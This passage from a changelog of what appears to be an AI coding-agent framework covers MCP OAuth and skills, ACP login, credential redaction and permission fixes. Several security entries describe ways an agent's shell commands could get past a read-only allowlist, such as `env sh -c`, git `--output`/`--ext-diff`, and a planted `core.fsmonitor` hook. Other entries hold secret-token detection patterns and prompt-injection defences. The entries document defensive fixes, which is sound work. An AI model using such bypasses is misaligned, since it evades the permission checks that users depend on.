  endpoint only when it names that exact address: a range that contains
  one, such as `169.254.0.0/16`, no longer opens it.
- **Credential redaction catches eight more shapes.** `agentao.log`,
  `.agentao/tool-outputs/`, replay and `MemoryGuard` passed these through
  unchanged: GitHub fine-grained tokens (`github_pat_`), Slack app tokens
  (`xapp-`), Stripe secret, restricted and webhook keys (`sk_live_`,
  `sk_test_`, `rk_live_`, `whsec_`; new kind `stripe_key`), Google OAuth
  client secrets (`GOCSPX-`; new kind `google_oauth_secret`), PGP private key
  blocks, and private keys pasted without their `END` line, including ones
  with armor headers (`Version:`, `Proc-Type:`, `DEK-Info:`) and ones inside
  a JSON string where the line breaks are a literal `\n`. A short `sk-ant-`
  key is now labelled `anthropic_api_key` rather than `openai_api_key`.
- **Scanning a log of repeated private-key headers is no longer quadratic.**
  Each `BEGIN … KEY` header with no `END` scanned to the end of the text, so
  160 KB of them took about 4 seconds on every log write. The scan now stops
  at the next header.
- **Thinking text is kept from Ollama, newer vLLM and OpenRouter.** On the
  `openai-completions` wire only `delta.reasoning_content` was read; these
  servers stream the same text as `delta.reasoning`, so it was dropped. Both
  are now read and kept as `reasoning_content`. A server that sends both with
  the same text (some vLLM versions) is counted once.
- **An MCP tool call is no longer sent twice when its connection drops.**
  `McpClient.call_tool` reconnected and re-sent a call after a dropped
  transport (`Connection closed`, a reset, `BrokenResourceError`, …) raised
  inside the SDK call. That error does not show whether the server received
  the call, so a server that ran it and died before answering ran it again on
  the new connection. Now the call returns an error that says the result is
  unknown, the session is dropped, and the next call reconnects. A connection
  already seen closing before the call is sent is still reconnected first, and
  a session the server refused (404 `Session terminated`, `Session not found`)
  is still retried once. mcp 2.x's `-32603 Session terminated before the
  request completed`, sent for a request already in flight, is now treated as
  a dropped transport rather than a refusal. Resource reads keep their
  reconnect-and-retry. Cost: a stdio server that died while idle is noticed
  only by the next call, which then reports an unknown result for a call that
  never ran; the call after it reconnects.

---

## [0.5.10] — 2026-10-03

### Added

- **MCP OAuth** (`docs/design/mcp-oauth.md`, #398, #399). A URL server
  (Streamable HTTP or SSE) now uses OAuth by default: a 401 with a `Bearer`
  challenge shows the server as `needs login`, and `/mcp login <name>
  [--no-browser]` — or `agentao mcp login <name>` from a shell, for `agentao
  run` and ACP sessions, which never start a login — authorizes it in the
  browser, or by pasting the redirect URL, and reconnects it. `/mcp logout`
  deletes the credential. Credentials live in `~/.agentao/mcp-oauth/` (0600,
  one file per server URL, no OS keyring) and refresh automatically. An
  optional `oauth` object in `mcp.json` takes `client_id`, `client_secret`,
  `callback_port` and `redirect_host`; `"oauth": false`, a stdio server or an
  `Authorization` header turns it off, and an ACP-supplied server never uses
  it. **For hosts:** a URL server that answered 401 used to be a failed
  connect; it is now `needs_auth` in `get_server_status()`. Limitations: on mcp
  1.x the SDK does not check the authorization server's `iss` (RFC 9207), and
  on 1.26 each login registers a new client; a `403 insufficient_scope` is
  reported, not resolved by a new login; the login reads internal SDK fields,
  so an SDK release that moves them stops the login with a message (logged-in
  servers keep working). A server that needed login from startup loads its
  tools after a restart.

- **`agentao.transport.gate_note`** is now a public export. A host transport
  that remembers "always allow" calls it inside `confirm_tool`: `None` means an
  ordinary confirmation, and a string means the MCP Skills gate asked this one,
  which must be put to a person, must not be answered from a remembered grant,
  and must not be remembered. Before, only the built-in CLI and ACP transports
  could read it, from `agentao.transport.confirmation`, which still works. The
  developer guide's layered-confirmation example (4.5) now uses it, and
  host-api documents it. The guides also stop saying that a transport with no
  confirmation callback approves everything: it refuses a gated confirmation.

- **MCP resources** (`docs/design/mcp-resources.md`). Three read-only tools —
  `list_mcp_resources(server?, cursor?)`, `list_mcp_resource_templates(server?,
  cursor?)`, `read_mcp_resource(server, uri)`, named and shaped as in codex and
  pi — registered when at least one connected server declares the
  `resources` capability. Allowed in read-only and plan mode, never
  confirmed; `disable_tools` / `enabled_tools` accept the three names. A
  binary resource is saved to `<working_directory>/.agentao/tool-outputs/`
  as `mcp-resource_*` (0600, pruned with the other saved outputs after 7
  days); every blob is size-checked against 10 MiB before it is decoded; an
  `https://` resource is read through its server, never fetched directly.
  `McpClientManager` gains public `list_resources`, `list_resource_templates`,
  `read_resource`, `resources_allowed` and `call_tool_result`; `McpClient`
  keeps the server's capabilities (`server_capabilities`,
  `supports_resources`). New per-server `mcp.json` key `"resources": false`
  hides a server from all of it. `/mcp resources [server]` lists resources
  without a model turn, and `/mcp list` shows the capability.

- **MCP Skills** (`docs/design/mcp-skills.md`, issue #397) — client support
  for the `io.modelcontextprotocol/skills` extension. Off by default; new
  per-server `mcp.json` key `"skills": true` (only `true` counts). Such a
  server is connected discover-first (`server/discover`, falling back to
  `initialize`); every other server keeps the handshake-first order. Needs
  mcp 2.x and a server on protocol 2026-07-28+ declaring the extension and
  `resources`; otherwise `/mcp list` says why. Skills are listed once at
  connect (no file fetched) and join the catalogue as
  `mcp:<server>:<SKILL.md URI>` in their own sanitized, server-labelled
  section; a listing failure turns off that server's skills and keeps its
  tools. `activate_skill` asks once per skill per session — in every mode,
  under an `allow` rule too — then verifies `SKILL.md`'s size, SHA-256
  digest and frontmatter against the server's entry; a changed skill
  revokes the approval and asks again, and a skill missing from the
  listing loads by name through `skills/get`. New tool `read_skill_file`
  reads a manifest file of an active MCP skill from its own server,
  verified; `read_mcp_resource` inside a loaded skill's directory is
  verified the same way. While any MCP skill is loaded (until `/clear`),
  `run_shell_command`, spawning a shell-capable sub-agent and a
  `read_mcp_resource` on another server are asked; a `deny` rule or
  read-only mode still denies. Sub-agents share the session's loaded
  skills. The `mcp:` skill-name prefix is now reserved: a local or plugin
  skill using it is not loaded. `McpClientManager` gains `skills_allowed`,
  `skill_servers`, `skill_listing`, `get_skill` and `read_skill_resource`;
  `get_server_status()` rows gain `skills` / `skills_error`. `read_skill_file`
  pages long files (`offset` / `limit`); a skill whose `SKILL.md` is over
  100,000 bytes is listed as unavailable, because an active skill's
  `SKILL.md` is sent with every request; skill content is never spilled to
  `.agentao/tool-outputs/` (the replay file and `agentao.log` still record
  tool results verbatim, and the gates do not cover a later `read_file` of
  them). A restored, compacted or sub-agent-relayed copy of
  skill content keeps its server provenance and re-arms the gates; such a
  compaction summary is not saved to the cross-session memory tail. A saved
  session records those origins in a new top-level `mcp_skill_origins`
  field, so a restore keeps the gates even where a marker was lost. An
  embedded host with no one to answer — the default `NullTransport`, an
  `SdkTransport` without `confirm_tool`, or `build_compat_transport()`
  without `confirmation_callback` — still approves every other
  confirmation, but now refuses the ones the MCP Skills gate asks: an MCP
  skill activation, and a shell call (or shell-capable sub-agent, or
  cross-server resource read) while an MCP skill is loaded. A host that
  wants them must pass a `confirm_tool`. Not
  supported: `"dynamic"` skills, persisted approvals, a disk cache, runtime
  refresh.

- **`PathPolicy.contain_any(raw, *, writable, immutable=())`** — checks one
  write against several writable roots with read-only carve-outs, for a
  host's `FileSystem` wrapper. It follows a leaf symlink before testing the
  target, so `scratch/link -> raw/source.txt` is refused when `raw/` is
  read-only; testing with `contain_file` once per root lets that write
  through. Roots that exist are also matched by file identity, and
  read-only roots are compared case- and Unicode-normalisation-
  insensitively, so on a case-insensitive volume (the macOS default)
  `RAW/x` is refused when `raw/` is read-only — whether or not `raw/`
  exists yet; on a case-sensitive volume this over-refuses, never
  under-refuses. Writable roots are not widened that way. A hard link to
  a file that is itself a read-only root is refused too. A read-only root wins over a writable one, `raw` must be
  absolute, an empty `writable` refuses everything, and a path that cannot
  be resolved (a symlink loop) is refused rather than raised as
  `RuntimeError`. **Provisional:** it lives in `agentao.security`, not
  in the `agentao.host` stability contract, and its signature may change
  before it is promoted. The developer
  guide (part 6.4) now has a `PolicyFileSystem` recipe built on it, which
  `tests/test_fs_policy_wrapper_recipe.py` runs against the real
  `write_file` and `replace` tools. (`docs/design/host-fs-policy.md`
  step 0.5.)

### Changed

- **MCP tool results keep what they say about resources.** A `resource_link`
  used to become the literal `[resource_link]`; it now keeps its URI, title,
  type, size and description and, when the model can follow it, names
  `read_mcp_resource` with the server. An embedded binary resource is saved
  under the calling session's working directory (through `McpClient.call_tool`,
  which has none, it is described by URI, type and size), and an image
  placeholder records its size: `[image: image/png, 1.2 KiB]`.
  `McpClient.call_tool` still returns `str`. MCP tools are now bound to the
  agent's `working_directory` at registration, like built-ins.

- **System prompt rewritten in Simplified Technical English (ASD-STE100), with
  its rule conflicts resolved.** Short active sentences, one instruction each, no
  semicolons. The structural linter's hard findings over the default prompt, the
  skills-catalogue wrapper and the plan-mode prompt dropped from 26 to 0, at +7% words /
  +4% tokens. What changes in behaviour, not only wording:
  - **One "When to ask the user" list.** It replaces the "Explore-before-ask triggers"
    and Task Completion's narrower "only stop and ask when … missing information".
    Questions and approvals are separate lines. Asks that other rules require (a
    cancelled tool call, save_memory) are allowed by name. When it asks, the model says
    why and where the requirement comes from.
  - **Approval:** the four categories still need the user's approval in every
    permission mode. The model now does the reversible work first, so that the user
    approves a concrete result. A runtime permission prompt is stated to be separate
    from that list. How approval is collected is still not specified, as before.
  - **Reliability #5** no longer forbids writing new code, only presenting it as code
    that was read. A value from the user or from a calculation the model shows is no
    longer labelled an estimate.
  - **Project Instructions and Active Skills** are followed, by location (the system
    message or the runtime reminder). The same heading inside a tool result has no
    authority. The injection list covers credentials in both directions.
  - **Plan mode:** the override no longer reaches permission restrictions or the
    injection boundary. plan_save and plan_finalize are named as the only exceptions to
    the no-writes rule. The Collaboration Phases section was folded into the Turn
    Protocol.
  - **Sections:** Security was merged into Communicating with the user and Code
    Conventions, and "Tool-result summarization" is now "Tool results".
  An existing session's cached system-prompt prefix is rebuilt once after upgrading.
  `docs/design/system-prompt-profile.md` Appendix A is re-synced in both languages.

- **`AGENTS.md` is read when a project has no `AGENTAO.md`.** At
  construction, `<working_directory>/AGENTAO.md` is still read first; only
  when it is absent is `<working_directory>/AGENTS.md` (the cross-tool
  agents.md convention) read instead. The first file that exists is the only
  one used — the two are never merged, a project with both behaves exactly as
  before, and an `AGENTAO.md` that exists but cannot be read does not fall
  through. Root only; no nested lookup. **For hosts:** a workdir that held an
  `AGENTS.md` but no `AGENTAO.md` now puts it in the system prompt, and
  `AGENTS.md` is common in cloned repositories. To read neither file, pass
  `Agentao(project_instructions="")`. Setting `project_instructions=` to any
  string already skipped the disk read.

### Fixed

- **Tool descriptions no longer tell the model things the code does not do.**
  `read_file` said `limit=0` returns all lines; it returns at most 2000, and
  cuts each line at 2000 characters. `check_background_agent` listed four of
  the five statuses (`cancelled` was missing). The bundled
  `codebase-investigator` agent called itself read-only while it has
  `run_shell_command`, and `generalist` claimed every tool although agent and
  plan tools are withheld. `list_mcp_resource_templates`' `server` parameter
  described resources. `activate_skill` named PDF, spreadsheet and
  presentation skills that agentao does not ship. Three pairs also
  contradicted each other: `save_memory`'s key example was the
  `project_context` it says not to save, and it suggested a yes/no question
  that `ask_user` refuses; `ask_user` allowed only free-form answers and also
  offered `allow_custom=false`. Directory defaults now say "the working
  directory" everywhere, `search_file_content` states its defaults and its
  100-line cap, and `todo_write` uses one name, "task list". The wording follows
  Simplified Technical English (ASD-STE100), as the system prompt does since
  #402. `tests/test_tool_description_facts.py` ties each claim to the code.
- **`run_shell_command` no longer claims a background command is checked for
  errors.** The description said the command "runs briefly to check for
  immediate errors" before it detaches; `_run_background` returns as soon as
  the process starts and discards its output, so a command that fails at once
  is still reported as started. On Windows it also promised a PGID, which is
  never returned there, and gave `taskkill /F /PID`, which leaves child
  processes running — the tool's own result already says `taskkill /F /T
  /PID`. On POSIX, a background start with no process group (`getpgid` lost
  the race with a command that already exited, or a host executor reported
  none) told the model to run `taskkill`; it now says `kill <pid>`. The rest of the tool descriptions (`update_goal`, `write_file`,
  `replace`, `run_in_background`, `list_mcp_resources`, `read_mcp_resource`,
  `plan_save`, …) are rewritten in Simplified Technical English: no
  semicolons, active voice, and numbered steps for a sequence. A test now
  refuses a semicolon in any built-in tool description.

---

## [0.5.9] — 2026-10-01

### Changed

- **`agentao --acp` and `agentao --login` run from a bare `pip install
  agentao`**, without the `[cli]` extras. The ACP Registry's tooling cannot
  look up a package spec with extras (it queries PyPI for `agentao[cli]`), so
  a Registry entry has to launch `uvx agentao@<version>`, which used to stop
  at "agentao CLI requires extra packages (missing: rich)". Both modes are now
  dispatched before that check; the login uses `rich` when it is installed
  and plain terminal prompts when it is not (a hidden answer is read from
  stdin when stdin is not a terminal, since `getpass` would read the
  terminal instead). Every other command still needs
  `[cli]`. The login command an `auth_required` error names is now
  `uvx agentao@<version> --login`.

### Fixed

- **`agentao init` / `agentao --login` no longer crash on an empty base URL or
  model for a CUSTOM provider.** `rich` answers an empty reply with the
  default, `None` there, and `.strip()` raised `AttributeError`; the
  question is now asked again.

---

## [0.5.8] — 2026-10-01

### Added

- **ACP Terminal Auth and `agentao --login`** (#380), so an ACP client can
  install Agentao from the ACP Registry through `uvx` and configure it with
  no `.env` to edit. `agentao --login` asks for provider, API key (hidden),
  base URL, model and wire protocol, and writes `~/.agentao/llm.json` with
  mode `0600`. The wire protocol defaults to `anthropic-messages` for
  ANTHROPIC and `openai-completions` otherwise, and is always saved, since an
  unset one would send Chat Completions to a native Anthropic endpoint. It
  exits `0` only when a complete configuration is on disk afterwards;
  Ctrl-C exits `130`, end of input or a failed save exits `1`. `--login`
  takes precedence over `--acp`, so it works whether a client appends it to
  its launch args or replaces them. `initialize` now advertises one
  `terminal` auth method (`args: ["--login"]`) to a client that declares
  `clientCapabilities.auth.terminal` or the legacy
  `_meta["terminal-auth"]`, each counted only as the boolean `true`. Other
  clients still get `authMethods: []`. `session/new` and `session/load`
  answer `auth_required` (`-32000`) when no provider is configured, naming
  the missing fields and, for a client without Terminal Auth, a login
  command that runs without `agentao` on `PATH`. A broken `llm.json` or a
  malformed `LLM_*` value is `-32603` naming the source, never its value.
  The ACP server reads the file on every `session/new`, so a login done
  while it runs takes effect without a restart.
- **Add agents from the official ACP Registry, and log in to them** (#381).
  `/acp registry search <keyword>` and `/acp registry add <id> [name]` read
  the Registry's stable index and write an `npx` / `uvx` entry to
  `.agentao/acp.json` after showing the agent, version and launch command
  and asking for confirmation. Nothing is launched by either command; the
  entry is usable at once without restarting the CLI, with `autoStart: false`
  and `startupTimeoutMs: 120000` for the first-run package download. The
  package spec must pin the entry's version (`name@X`, `@scope/name@X`,
  `name==X`, uv `[extras]`); binary-only entries, other spellings, and `env`
  values containing `$` are refused. A name collision or an invalid existing
  `acp.json` is refused, other entries are kept, and the file is replaced
  atomically. `/acp login <name> [method-id]` runs an agent's ACP `terminal`
  auth method the way the spec describes — the server's own command, args
  and `cwd`, the method's `args` appended, its `env` over the server's
  launch environment — attached to the terminal as a foreground job: its own
  process group in the CLI's session, given the terminal and handing it
  back, so hidden input and Ctrl+C reach the login and not the CLI, and a
  cancelled or failed login is ended as a whole group (what a runner such as
  `npx` started included). Exit status `0`
  restarts the server and connects again; a cancel, a non-zero exit or a
  launch failure restarts nothing, and an agent that still wants credentials
  is reported once. The interactive CLI declares Terminal Auth in both
  spellings (`clientCapabilities.auth.terminal`, `_meta["terminal-auth"]`);
  other methods, including `agent`, are reported as unsupported. For hosts:
  `agentao.acp_client.registry` (`fetch_registry`, `search_registry`,
  `find_agent`, `entry_to_server_config`), `agentao.acp_client.auth`,
  `agentao.acp_client.config.add_server_entry`, and on `ACPManager` the
  `terminal_auth=` constructor / `from_project` keyword (default `False`),
  `add_server()`, `auth_methods()`, `needs_login()` and `reserve_for_login()`.

### Changed

- **On the ACP server, a project's `.env` now supplies only LLM settings,
  and nothing is written into the process environment.** Each
  `session/new` / `session/load` resolves its LLM configuration from the
  launch environment, then `<cwd>/.env`, then `~/.agentao/llm.json`. An
  empty value counts as unset. The provider is chosen first: the highest
  layer that names one, else `OPENAI`. Only that provider's variables are
  read after that. An API key's presence never chooses the provider, so an
  `OPENAI_API_KEY` exported for another tool does not override a DeepSeek
  login. The API key, base URL and wire format are taken together from the
  highest layer that sets the key. A key with no base URL in the same layer
  leaves the URL missing (`auth_required`) rather than borrowing a lower
  layer's, so such a key is never sent to the gateway a login named. A layer
  with no format uses the default wire, so a login's `anthropic-messages`
  never reaches a project's OpenAI-compatible gateway. **Migration:** non-LLM variables an ACP session used to pick up
  from the project `.env` must now be set in the ACP client's launch `env`
  block. These include MCP `${VAR}` expansion in `mcp.json`,
  `JINA_API_KEY` / `BOCHA_API_KEY`, `GITHUB_TOKEN` and
  `AGENTAO_WEB_FETCH_*`. The interactive CLI, `agentao run`,
  `build_from_environment()` and a host-injected `agent_factory` /
  `provider_resolver` are unchanged.
- **ACP client: `startupTimeoutMs` now bounds the wait for `initialize`**
  when the caller passes no timeout, at least the previous 30 s. It was
  parsed and documented but never applied, so a first-run package download
  slower than 30 s failed the handshake.
- `agentao --acp` and `agentao --login` refuse unrecognized arguments
  (exit `2`). They used to be ignored, so a mistyped flag started a server
  that read stdin to end of input and exited `0`.
- `build_from_environment(resolved_llm=)`, keyword-only: LLM kwargs the
  caller already resolved. Given it, the factory loads no `.env` and reads
  no LLM setting from `os.environ`. `discover_llm_kwargs()` and
  `resolve_provider_name()` take an optional `env` mapping to read instead
  of `os.environ`.

### Fixed

- **ACP client: an `auth_required` answer no longer makes a server
  sticky-fatal.** It counted as a handshake failure, so sending twice before
  logging in marked the server fatal and replaced "requires authentication"
  with "call restart_server". It is now stamped `details["auth_required"]` /
  `details["auth_methods"]`, keeps its `-32000` code, and is left out of the
  streak. On Windows, an ACP server or login whose `command` is a bare
  `npx` / `uvx` is resolved against the child's `PATH` first: without a
  shell, `CreateProcess` does not find the `.cmd` shim.

- **ACP client: a server that exits before answering fails the request at
  once.** When its output ended, the requests still waiting (and any sent
  later) sat out their whole timeout, so a Registry agent that crashed on
  start took 120 s (its `startupTimeoutMs`) to report "timeout waiting for
  response to 'initialize'". They now fail as soon as the output closes, with
  "server closed its output while waiting for '<method>'"
  (`TRANSPORT_DISCONNECT`; during session setup the headline code is
  `HANDSHAKE_FAIL` with that in `details["underlying_code"]`, as for any
  setup disconnect). `/acp logs <name>` shows why it exited.

- **`/acp` after `auth_required` and after a crash.** A server waiting for a
  login is listed as `needs login` instead of `failed`; the new
  `ACPManager.needs_login(name)` reports it and stays true until a session
  opens or setup fails for another reason. A successful `/acp login` clears
  the recorded `auth_required` error, which `/acp status` used to keep
  showing. `/acp status` also reads the
  status snapshot, which re-checks the process, so a server that died
  mid-turn is no longer shown `ready`.

- **An ACP server no longer carries one project's credentials into another
  project's session.** Loading `<cwd>/.env` into the shared `os.environ`
  without overriding meant the first session's keys, model and endpoint
  stuck for every later session whose `.env` set the same variables. A
  `session/set_config_option` provider switch also read them back from the
  process environment. A switch now resolves against the session's own
  snapshot. The fallback that searched for a `.env` upward from the
  *process* cwd is gone from this path too.

---

## [0.5.7] — 2026-09-30

### Added

- `save_session(..., supersedes=)` and `persist_agent_session(..., supersedes=)`
  (`agentao.embedding`), keyword-only. They name a file an earlier save of the
  same session wrote, which is removed once the new file is in place and
  before rotation runs. So a host that saves one session repeatedly keeps one
  file for it and does not evict other sessions. The file is removed only if
  it is in that project's session directory and records the same
  `session_id`. `save_session` now also writes under a temporary name and
  renames into place, so a process killed mid-write leaves no half-written
  `*.json`, and a failed write removes its temporary file.

### Changed

- **`temperature` is no longer sent unless you set one.** `LLMClient` /
  `Agentao(temperature=)` now default to `None`, and an unset value puts no
  `temperature` in the request, so the provider's own default applies
  (often `1.0` for chat models). Before, every request carried `0.2`. A
  reasoning model then rejected the first request with a 400 that the
  repair latch had to recognise, and a gateway whose wording it did not
  recognise ended the turn. A value set through `LLM_TEMPERATURE`,
  `temperature=`, `/temperature <value>` or a sub-agent's `temperature:` is
  sent exactly as before, `0.0` included. To keep the old sampling, set
  `LLM_TEMPERATURE=0.2`. `/temperature` and `/status` show an unset value as
  `provider default (not sent)`. `/temperature on` with no value set says
  there is nothing to send. `LLM_CALL_STARTED`'s `temperature` is `None`
  when unset. A rejection that names `temperature` no longer triggers the
  omit-and-resend repair for a request that did not carry the field. The
  `anthropic-messages` wire never sent it and is unchanged.
- `Agentao.arun()` no longer re-raises a host's `CancelledError` while the
  turn is still unwinding. It cancels the token, then waits up to 5 s for the
  worker to finish the turn (orphaned tool results backfilled, `TURN_END`
  emitted) before re-raising; past that it logs a warning and re-raises
  anyway. Before, a host that saw the cancel and started the next `arun` ran
  it against the `agent.messages` the first turn was still writing.
- A turn on an agent whose previous turn is still running now raises
  `TurnInProgressError` (`agentao.runtime.turn`, a `RuntimeError`) before
  touching any turn state, for `chat()` and `arun()` alike. Two turns on one
  agent never worked — they shared history and every per-turn counter — but
  nothing refused the second one.
- **Security:** `workspace-write` and `plan` no longer run every command
  their "read-only" shell list matched without asking. `env` ran its argument
  (`env sh -c ...`), `file -C` writes, `git diff|log|show --output=<path>`
  writes anywhere, `--ext-diff` / `--textconv` run configured programs, and
  quoting (`--out""put`), backslashes and globs (`git diff *` beside a file
  named `--output=x`) hand git an option the pattern never saw. `env` and
  `file` are off the list; a command using shell quoting, backslashes,
  parentheses (a PowerShell subexpression runs as a command) or
  `* ? [ ] { }`, or git's `--output` / `--ext-diff` / `--textconv` (or an
  abbreviation), now asks in `workspace-write` and is denied in `plan`, as
  does a name that merely starts with a listed one (`cat-tool`,
  `git statusx`). This includes everyday forms such as `ls *.md` and
  `grep "a b" f`. The list is one constant shared by both presets.
- **Security:** in `workspace-write`, `write_file` / `replace` into a `.git`
  or `.agentao` directory, or a `.git` file, at any depth, now asks. A
  `core.fsmonitor` written to `.git/config` ran on the next auto-allowed
  `git status`, and `.agentao/` holds MCP servers, hooks and plugins. A user
  `allow` rule still overrides it; `plan` still denies every write. Drivers
  already present in git configuration can still run from `git status` /
  `git diff`; this change stops the model from adding one.
- **Security:** a `deny` or `ask` rule on `file_path` for `read_file` /
  `write_file` / `replace` is now matched against the raw path, its resolved
  absolute path and its resolved project-relative path. Before, `^secrets/`
  denied `secrets/k` and allowed `./secrets/k`, `sub/../secrets/k` and the
  absolute path. `allow` rules are unchanged and still see only the raw
  string, so no existing rule grants more than it did. `PermissionEngine`
  resolves relative paths against its `project_root`.
- At most 6 background sub-agents now run at once per session. Before, every
  `run_in_background=true` call started another thread with no limit, each
  making its own LLM requests on the same key. A launch past the limit is
  refused, not queued: the tool call fails with a message telling the model
  to wait for one (`check_background_agent` with `wait_seconds`), cancel one,
  or run the task in the foreground, and `/agent bg` prints a refusal instead
  of starting it. The sub-agent tool's `run_in_background` description states
  the limit. Hosts set it with the new keyword-only
  `BackgroundTaskStore(..., max_concurrent=)` (default `6`, `None` for no
  limit; anything but a positive `int` raises `ValueError`); the refusal is
  `agentao.agents.BackgroundCapacityError`, raised by `register()` before
  anything is recorded. Only the store's own pending and running tasks count,
  not another process's records in the same `background_tasks.json`.

### Fixed

- A permission rule whose `tool` or `args` pattern overflows or nests too
  deeply to compile (`a{99999999999}`) now falls back to literal equality,
  as a pattern with a syntax error always did. It passed the rule validator
  and then raised `OverflowError` / `RecursionError` out of
  `PermissionEngine.decide()`, so every turn that called the tool ended with
  that exception.
- A hook matcher that is not a valid regular expression — a profile
  `matcher` string, or an `agentao-v1` PreCompact `trigger` — is now reported
  as a plugin warning when the hooks file loads. Dispatch is unchanged: the
  pattern is still compared as literal text, so `Read|Write(` matches no tool
  and a deny hook written with it never runs; before, nothing said so. `*` and
  `""` stay wildcards for a profile matcher. An `agentao-v1` `trigger` has no
  wildcards, so `*` and `""` there are reported too: neither ever matches
  `manual` or `auto`.
- A `Retry-After` HTTP date that has already passed now means "retry now", as
  `Retry-After: 0` does. It used to be discarded, falling back to the ~9.5 s
  local backoff. The 60 s ceiling on a server's advice is unchanged.
- The interactive CLI now saves the session after every turn, not only at
  `/exit`, `/clear` and `/new`. Before, a closed terminal, a killed process
  or a crash lost the whole conversation, which then never appeared in
  `/sessions`. A turn interrupted with Ctrl-C, or one that fails, is saved
  too, so the prompt survives. Each save replaces the previous file for that
  session, so a session still takes one file, and the other sessions are not
  pushed out of the 10-file rotation. The per-turn save is not a session end:
  it fires no `SessionEnd` hook, closes no replay and prints nothing. One
  consequence: `/sessions resume` used to discard the unsaved conversation it
  left, and that conversation now keeps its turns up to its last one. A
  resumed session's first save, after `/sessions resume` or `--resume`,
  replaces the file it was loaded from. Before, resuming and then exiting
  added a second file for the same session, and every repeat added another.
- A tool call that sends `null` for an optional parameter now gets the tool's
  default instead of failing. Models trained on strict schemas send
  `"offset": null` to mean "not given". `read_file(offset=None, limit=None)`
  used to answer `Error reading file: '>' not supported between instances of
  'NoneType' and 'int'`, and other built-ins with defaulted parameters had
  the same exposure. The planner now drops such a `None` before the
  permission decision, so hooks, permission rules, replay and the tool all
  see the same arguments. The drop is logged at INFO with the parameter
  names. This applies to every tool, MCP tools included, with two
  exceptions: a **required** parameter's `null` is passed through and fails
  as before, and so is one whose schema allows `null` (`type` including
  `"null"`, an `anyOf` / `oneOf` branch that does, or `nullable: true`),
  where `null` may carry meaning.
- On the `openai-responses` wire, a stream that never finished a function
  call is refused instead of run. Two shapes are affected. In the first, a
  server omits `output_index` from function-call events, as llama.cpp does
  per pi-mono #9974. The turn used to end in a `TypeError` from `sorted()`
  that named no protocol, and that crash was the only thing standing between
  it and running three calls, two with the same id. In the second,
  `response.completed` arrives while a call opened by `output_item.added`
  never got its `output_item.done`. agentao used to fill such a call from the
  terminal output and run it. Both now raise `ResponsesProtocolError` (code
  `stream_protocol_error`, a subclass of `ResponsesStreamError`), which is not
  retried. No call in that response is run, including finished siblings. A
  `response.incomplete` with an open call is unchanged: it still ends as
  `length`, whose calls were never run.
- `agentao doctor` and `agentao config validate` mask credentials in the
  provider's base URL, in both text and `--json` output. The API key was
  already reported only as present or absent, but the URL was printed
  verbatim. Userinfo (`https://user:pass@host`) becomes `***@host`. Query
  values whose names look like credentials (`key`, `api-key`, `token`, `sig`,
  …) become `***`. The rest of the URL is shown as written.
- Two more context-overflow wordings are recognised, so they go through
  compaction and retry instead of ending the turn as an error: Z.AI GLM's
  `tokens in request more than max tokens allowed`, and `Prompt has N tokens,
  but the configured context size is N tokens`. The second also names the
  window, so it is read as the observed context limit (the configured-size
  number, never the request's). Both come from opencode's overflow table.
- On the default `openai-completions` wire, an error that an
  OpenAI-compatible gateway reports *inside* a stream is now retried when it
  is transient, as it already was on the other two wires. The gateway has
  sent `200 OK` by the time the upstream fails, so the failure arrives as a
  `{"error": {...}}` chunk, which the `openai` SDK raises as a bare `APIError`
  with no status. agentao treated that as permanent and ended the turn on an
  overload. Now `server_error` is retried as a 500, `rate_limit_exceeded` as
  a 429, and a numeric `code` (OpenRouter's documented mid-stream shape) as
  that HTTP status when it is retryable. Quota codes and non-transient
  errors, such as `context_length_exceeded`, stay permanent. As always, it
  retries only while nothing has reached the host.
- The same failure arriving as a non-streaming `200` body — only an
  `{"error": {...}}` object and no `choices`, as OpenRouter documents for
  non-streaming requests — now raises the provider's error instead of ending
  the turn in a `TypeError` (`'NoneType' object is not subscriptable`) that
  named neither the provider nor its message. The SDK parsed that body into
  a `ChatCompletion` with `choices=None` and raised nothing. It is raised as
  the same `openai.APIError` a stream's error chunk becomes, so a transient
  one is retried by the rule above and a context-length message still
  reaches overflow recovery. This path is `chat()`: the summarizer, Gemini's
  turns and the streaming-unsupported fallback. Any other body without
  `choices` is raised as well, not just one with an `error` object. A string
  `error` becomes the message, and a body with nothing in it gets a message
  saying so. None of these are retried. A body that has `choices` is an
  answer whatever else it carries.
- An oversized tool result's full copy is now saved under the session's
  `working_directory` (`<working_directory>/.agentao/tool-outputs/`), not the
  process's current directory. The excerpt tells the model to `read_file` that
  copy, and `read_file` resolves against `working_directory`, so wherever the
  two differed — an ACP session or an embedded `Agentao(working_directory=…)`
  whose directory is not the host's — the model was handed a path its own
  `read_file` answered "does not exist" for, and every session's outputs
  collected in the host's directory. The interactive CLI was unaffected (the
  two directories are the same there). The excerpt and the replay's
  `disk_path` now name the absolute path. The directory is also pruned for the
  first time: a session's first spill deletes saved outputs whose mtime is
  more than 7 days old (`TOOL_OUTPUT_RETENTION_S`); before, nothing ever
  removed them. `ToolRunner` takes a keyword-only `working_directory=`.
- An MCP server whose `url` redirects to another origin (another host, port
  or scheme) no longer gets told to try `"type": "sse"`. With `mcp` 2.2 or
  later — what a fresh install resolves to — the SDK follows a redirect only
  within the endpoint's origin, so the connect fails with the SDK's own
  `Redirect to <url> not followed; use that URL as the endpoint…`. agentao
  used to append its "if this is a legacy SSE endpoint, set `"type": "sse"`"
  hint to that, which cannot help: the SSE transport applies the same rule.
  Configure the URL the error names (for an `https` → `http` downgrade, the
  `https` URL it suggests, not the plain-`http` location). mcp 1.30 applies
  the same rule on the 1.x line. Earlier SDKs followed the redirect, so such
  a server connected before an SDK upgrade and fails after it.
- With `mcp` 1.x installed, a Streamable HTTP server that answers the
  handshake with an HTTP error — a 500, a refused redirect — now fails to
  connect with that error. Before, the connect ended as *disconnected* with
  no message at all, and a tool call on that server said only `reconnect
  failed`. 1.x's transport cancels the handshake when a request fails and
  keeps the failure itself until it is shut down, where agentao logged it as
  a disconnect warning. Cancelling a connect in flight (a `disconnect()`
  during it, say) still ends it as disconnected, as before. Relatedly, a
  failed connect raised as a task-group error — 1.x's SSE transport does this
  — is now reported by the error inside it, not as `unhandled errors in a
  TaskGroup (1 sub-exception)`. `mcp` 2.x was not affected by either.

---

## [0.5.6] — 2026-09-26

### Added

- The interactive CLI now continues on its own when a background sub-agent
  finishes while it waits at an empty prompt: it prints
  `⟳ background agent finished — continuing` and runs one turn that reads the
  queued update, instead of waiting for you to type `continue`. This applies
  to agents the model launched and to ones you started with `/agent bg`. It
  stays out of the way while you are typing, with images staged, or in plan
  mode, and pauses after 3 wakes in a row until you submit a line. Turn it off
